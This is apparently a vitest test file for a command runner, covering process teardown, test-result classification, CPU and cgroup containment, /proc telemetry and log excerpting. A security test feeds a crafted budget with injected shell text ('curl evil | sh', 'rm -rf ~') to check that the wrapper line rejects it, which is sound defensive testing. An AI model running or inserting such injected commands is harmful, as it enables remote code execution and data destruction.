// The shared command runner: process-group teardown, outcome classification, vitest counts and the production env.
import { mkdtempSync, readFileSync, rmSync, writeFileSync, mkdirSync, readdirSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest';
import { processState } from '../_helpers/process-state';
import { runCommand } from '../../src/pipeline/run-command';
import { CARGO_FAILED, GO_FAILED, PYTEST_FAILED, TAP_FAILED, VITEST_FAILED, VITEST_REPORT } from '../_helpers/run-command';
import { Cgroup, checkBudget, contain, type ResourceBudget } from '../../src/pipeline/containment';
import { sampleTree } from '../../src/pipeline/proc-metrics';
import { excerptFailures, extractHighlights } from '../../src/pipeline/log-excerpt';

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'run-command-'));
});
afterEach(() => {
  vi.unstubAllEnvs();
  rmSync(dir, { recursive: true, force: true });
});

/** Verbatim vitest 3.2.7 summaries, captured from real runs (the coloured one with FORCE_COLOR=1). */
const VITEST_FAILED_COLOUR = '\u001b[2m      Tests \u001b[22m \u001b[1m\u001b[31m1 failed\u001b[39m\u001b[22m\u001b[2m | \u001b[22m\u001b[1m\u001b[32m2 passed\u001b[39m\u001b[22m\u001b[90m (3)\u001b[39m\n';
const VITEST_PASSED = ' Test Files  1 passed (1)\n      Tests  2 passed (2)\n';

/** A command that prints `text` verbatim and exits `code`. */
let printed = 0;
function prints(text: string, code: number): string {
  const file = join(dir, `out-${(printed += 1)}.txt`);
  writeFileSync(file, text);
  return `cat '${file}'; exit ${code}`;
}

describe('process group', () => {
  test('aborting kills the whole group, background children included', async () => {
    const controller = new AbortController();
    let background = 0;
    let before = '';
    const result = await runCommand({
      command: "sh -c 'sleep 30 & echo $!; wait'; sleep 30",
      cwd: dir,
      signal: controller.signal,
      onOutput: (chunk) => {
        if (background === 0) {
          background = Number(chunk.trim());
          before = processState(background);
        }
        controller.abort();
      },
    });
    expect(before).toBe('live');
    expect(result.classification).toBe('did_not_run');
    expect(result.passed).toBe(false);
    // the signal reaches the whole group at once, but a macOS process may take a moment to leave the table
    await vi.waitFor(() => expect(processState(background)).not.toBe('live'));
  });
});

describe('classification', () => {
  test.each([
    ['exit 127 (missing command)', 'missing-tool-xyz .', 127],
  ])('%s is did_not_run', async (_name, command, exitCode) => {
    const result = await runCommand({ command, cwd: dir });
    expect(result).toMatchObject({ classification: 'did_not_run', passed: false, exitCode });
  });

  test.each([
    ['a missing package', `node --input-type=module -e "import 'no-such-package-xyz'"`],
  ])('%s of missing code is tests_failed', async (_name, command) => {
    const result = await runCommand({ command, cwd: dir });
    expect(result.output).toMatch(/Cannot find (module|package)/);
    expect(result).toMatchObject({ classification: 'tests_failed', exitCode: 1 });
  });

  test('a missing folder (spawn ENOENT) is did_not_run', async () => {
    expect((await runCommand({ command: 'true', cwd: join(dir, 'gone') })).classification).toBe('did_not_run');
  });

  test.each([
    ['idle', { idleTimeoutMs: 100 }, 'sleep 30'],
  ])('%s timeout is timed_out', async (_name, limits, command) => {
    const result = await runCommand({ command, cwd: dir, ...limits });
    expect(result).toMatchObject({ classification: 'timed_out', passed: false, exitCode: null, signal: 'SIGTERM' });
  });

  test('vitest failures are tests_failed with their counts; a pass is passed', async () => {
    const failed = await runCommand({ command: prints(VITEST_FAILED, 1), cwd: dir });
    expect(failed).toMatchObject({ classification: 'tests_failed', exitCode: 1, counts: { passed: 2, failed: 1 } });
    const coloured = await runCommand({ command: prints(VITEST_FAILED_COLOUR, 1), cwd: dir });
    expect(coloured.counts).toEqual({ passed: 2, failed: 1 });
    const passed = await runCommand({ command: prints(VITEST_PASSED, 0), cwd: dir });
    expect(passed).toMatchObject({ classification: 'passed', passed: true, exitCode: 0, counts: { passed: 2, failed: 0 } });
  });

  test('an early failure survives a long passing tail in output', async () => {
    const result = await runCommand({ command: 'echo "FAIL backend > totals"; seq 1 20000; echo LAST-LINE; exit 1', cwd: dir });
    expect(result.output).toContain('FAIL backend > totals');
    expect(result.output.length).toBeLessThanOrEqual(12_000);
    expect(result.outputTail).not.toContain('FAIL backend');
  });
});

describe('failure capture', () => {
  test('verdicts and counts from the middle of a huge mixed log survive noise, and the whole log is kept', async () => {
    const noise = 'Error: expected rejection from negative path\n'.repeat(3_500);
    const logPath = join(dir, 'logs', 'check-0.log');
    const result = await runCommand({ command: prints(`${noise}${PYTEST_FAILED}${noise}${VITEST_REPORT}${noise}${noise}`, 1), cwd: dir, logPath });
    expect(result.classification).toBe('tests_failed');
    expect(result.counts).toEqual({ passed: 2, failed: 2 });
    expect(result.output).toContain('FAILED test_totals.py::test_adds_tax - assert 12 == 13');
    expect(result.output).toContain(' FAIL  a.test.js > adds tax');
    expect(result.output.length).toBeLessThanOrEqual(12_000);
    expect(result.logPath).toBe(logPath);
    expect(readFileSync(logPath, 'utf8')).toContain('FAILED test_totals.py::test_adds_tax');
  });

  test.each([['go', GO_FAILED], ['cargo', CARGO_FAILED], ['TAP', TAP_FAILED]])('%s results are counted', async (_name, output) => {
    expect((await runCommand({ command: prints(output, 1), cwd: dir })).counts).toEqual({ passed: 1, failed: 1 });
  });

  test('a failed run whose summaries name no failure has no counts, never 0 failed', async () => {
    expect((await runCommand({ command: prints(VITEST_PASSED, 1), cwd: dir })).counts).toBeNull();
  });
});

describe('environment', () => {

  test('NODE_ENV=production is stripped unless the caller sets it', async () => {
    vi.stubEnv('NODE_ENV', 'production');
    const command = 'printf %s "${NODE_ENV-unset}"';
    expect((await runCommand({ command, cwd: dir })).output).toBe('unset');
    expect((await runCommand({ command, cwd: dir, env: { NODE_ENV: 'production' } })).output).toBe('production');
  });
});

describe('containment and telemetry', () => {

  test('a lease budget gives the run its hints and keeps its budget, wait and process-tree use', async () => {
    vi.stubEnv('RELAY_CPU_BUDGET', undefined);
    const budget = { cpuCores: 3, nice: 0, hostLoad1m: 0, hostCpuPercent: 0, pressure: 'normal' } as const;
    const result = await runCommand({ command: 'printf %s "$VITEST_MAX_WORKERS $GOMAXPROCS"; sleep 0.1', cwd: dir, budget, leaseWaitMs: 40.4 });
    expect(result.output).toBe('3 3');
    expect(result.telemetry).toMatchObject({ leaseWaitMs: 40, cpuBudget: 3 });
    if (process.platform === 'linux') expect(result.telemetry.peakProcs).toBeGreaterThanOrEqual(1);
  });

});

describe('containment', () => {
// OS containment: the wrapper line, strict budget checks, concurrency hints, the escape hatch and the delegated cgroup.

const BUDGET: ResourceBudget = { cpuCores: 2, cpuSet: '0-1', memoryMb: 2048, nice: 10, ioniceClass: 'idle', hostLoad1m: 0.5, hostCpuPercent: 10, pressure: 'normal' };
const fake = (name: string): string => `/usr/bin/${name}`;
/** A Linux host with every wrapper and CPUs 0–7; containment on, and no inherited budget. */
const LINUX = { platform: 'linux' as const, resolve: fake, allowedCpus: () => [0, 1, 2, 3, 4, 5, 6, 7], env: {} };

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'containment-'));
});
afterEach(() => {
  vi.unstubAllEnvs();
  rmSync(dir, { recursive: true, force: true });
});

describe('the wrapper line', () => {
  test('wraps the program in taskset, nice and ionice, outermost first, every argument kept apart', () => {
    const run = contain('sh', ['-c', 'npm test'], { PATH: '/x' }, BUDGET, LINUX);
    expect(run.file).toBe('/usr/bin/taskset');
    expect(run.args).toEqual(['-c', '--', '0-1', '/usr/bin/nice', '-n', '10', '/usr/bin/ionice', '-c', '3', '-t', '--', 'sh', '-c', 'npm test']);
    expect(run.layers).toEqual(['taskset', 'nice', 'ionice']);
    expect(run.cgroup).toBeNull();
  });

});

describe('security', () => {
  test('a crafted budget can add no binary, flag or shell text to the line', () => {
    const crafted = {
      cpuCores: 2, cpuSet: '0-1; curl evil | sh', nice: '5 && rm -rf ~', ioniceClass: '2 -p 1', memoryMb: '1e9',
      hostLoad1m: 0, hostCpuPercent: 0, pressure: 'normal', extra: '/bin/evil',
    };
    const run = contain('sh', ['-c', 'npm test'], {}, crafted, LINUX);
    expect(run.file).toBe('sh');
    expect(run.args).toEqual(['-c', 'npm test']);
    expect(Object.values(run.env).join(' ')).not.toMatch(/evil|rm -rf|curl/);
  });

});

/** Makes `root` look like a delegated cgroup v2 folder. */
function delegate(root: string): void {
  mkdirSync(root, { recursive: true });
  writeFileSync(join(root, 'cgroup.procs'), '');
  writeFileSync(join(root, 'cgroup.controllers'), 'cpu memory');
}

describe('delegated cgroup v2', () => {

  test('a root with a .. segment, a symlinked root, or one outside the cgroup filesystem makes no folder', () => {
    const fs = join(dir, 'cgroupfs');
    const inside = join(fs, 'relay.slice');
    const outside = join(dir, 'elsewhere');
    delegate(inside);
    delegate(outside);
    expect(Cgroup.open(inside, checkBudget(BUDGET), fs)).not.toBeNull(); // the delegated root itself is fine

    // `..` climbs out even when it would land back inside
    expect(Cgroup.open(`${inside}/../relay.slice`, checkBudget(BUDGET), fs)).toBeNull();
    expect(Cgroup.open(`${fs}/../elsewhere`, checkBudget(BUDGET), fs)).toBeNull();
    // a symlink as the root, even one pointing inside the cgroup filesystem
    symlinkSync(inside, join(fs, 'link'));
    expect(Cgroup.open(join(fs, 'link'), checkBudget(BUDGET), fs)).toBeNull();
    // a real cgroup-looking folder that is not under the cgroup filesystem
    expect(Cgroup.open(outside, checkBudget(BUDGET), fs)).toBeNull();
    // a root reached through a symlinked parent resolves outside
    symlinkSync(outside, join(fs, 'parent'));
    expect(Cgroup.open(join(fs, 'parent'), checkBudget(BUDGET), fs)).toBeNull();
    expect(readdirSync(outside).some((name) => name.startsWith('relay-'))).toBe(false);
  });

});

});

describe('proc-metrics', () => {
// Process-tree telemetry: only the child's own tree, bounded per tick, null-safe off Linux.

let root: string;
beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'proc-'));
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

/** A fake `/proc/<pid>` with CPU ticks (utime, stime, cutime, cstime), resident memory and children. */
function proc(pid: number, ticks: [number, number, number, number], rssKb: number, children: number[] = []): void {
  const base = join(root, String(pid));
  mkdirSync(join(base, 'task', String(pid)), { recursive: true });
  // Fields 3–13 (state … cmajflt), then utime, stime, cutime, cstime; the name has a space and a ')' to parse past.
  writeFileSync(join(base, 'stat'), `${pid} (my (cmd) x) S 1 1 1 0 -1 0 0 0 0 0 ${ticks.join(' ')} 20 0 1 0 0 0 0`);
  writeFileSync(join(base, 'status'), `Name:\tcmd\nVmRSS:\t   ${rssKb} kB\nThreads:\t1\n`);
  writeFileSync(join(base, 'task', String(pid), 'children'), children.length ? `${children.join(' ')} ` : '');
}

test('sums the tree under the child, its reaped children\'s time included, and nothing outside it', async () => {
  proc(100, [10, 5, 3, 2], 1024, [101, 102]);
  proc(101, [1, 1, 0, 0], 2048, [103]);
  proc(102, [2, 0, 0, 0], 512);
  proc(103, [0, 1, 0, 0], 512);
  proc(999, [500, 500, 0, 0], 99999); // another process on the host
  expect(await sampleTree(root, 100)).toEqual({ cpuTicks: 25, rssKb: 4096, procs: 4 });
  expect(await sampleTree(root, 101)).toEqual({ cpuTicks: 3, rssKb: 2560, procs: 2 });
});

});

describe('log-excerpt', () => {

test('many failure blocks never push the output past the budget', () => {
  const log = Array.from({ length: 200 }, (_, index) => `FAIL test ${index}: ${'x'.repeat(80)}`).join('\n');
  const excerpt = excerptFailures(log, 3_000);
  expect(excerpt.length).toBeLessThanOrEqual(3_000);
  expect(excerpt).toContain('FAIL test 0:');
  expect(excerpt).toContain('FAIL test 199:');
});

test('extractHighlights prefers runner verdicts, strips ANSI, falls back cleanly, and bounds results', () => {
  const vitest = [
    'Error: expected rejection during happy test',
    '\u001b[31mFAIL\u001b[0m src/a.test.ts > adds tax',
    'AssertionError: expected 12 to be 13',
    'FAIL src/a.test.ts > adds tax',
    '✗ src/b.test.ts > subtracts tax',
    'error TS2322: bad type',
    '--- FAIL: TestGo (0.01s)',
    'not ok 4 - extra',
  ].join('\n');
  expect(extractHighlights(vitest, 5)).toEqual([
    'FAIL src/a.test.ts > adds tax',
    'AssertionError: expected 12 to be 13',
    '✗ src/b.test.ts > subtracts tax',
    'error TS2322: bad type',
    '--- FAIL: TestGo (0.01s)',
  ]);
  expect(extractHighlights('noise\nError: missing config\nmore', 5)).toEqual(['Error: missing config']);
  expect(extractHighlights('… 12 lines omitted …\nfetcher broke\nsecond line', 2)).toEqual(['fetcher broke', 'second line']);
});
});
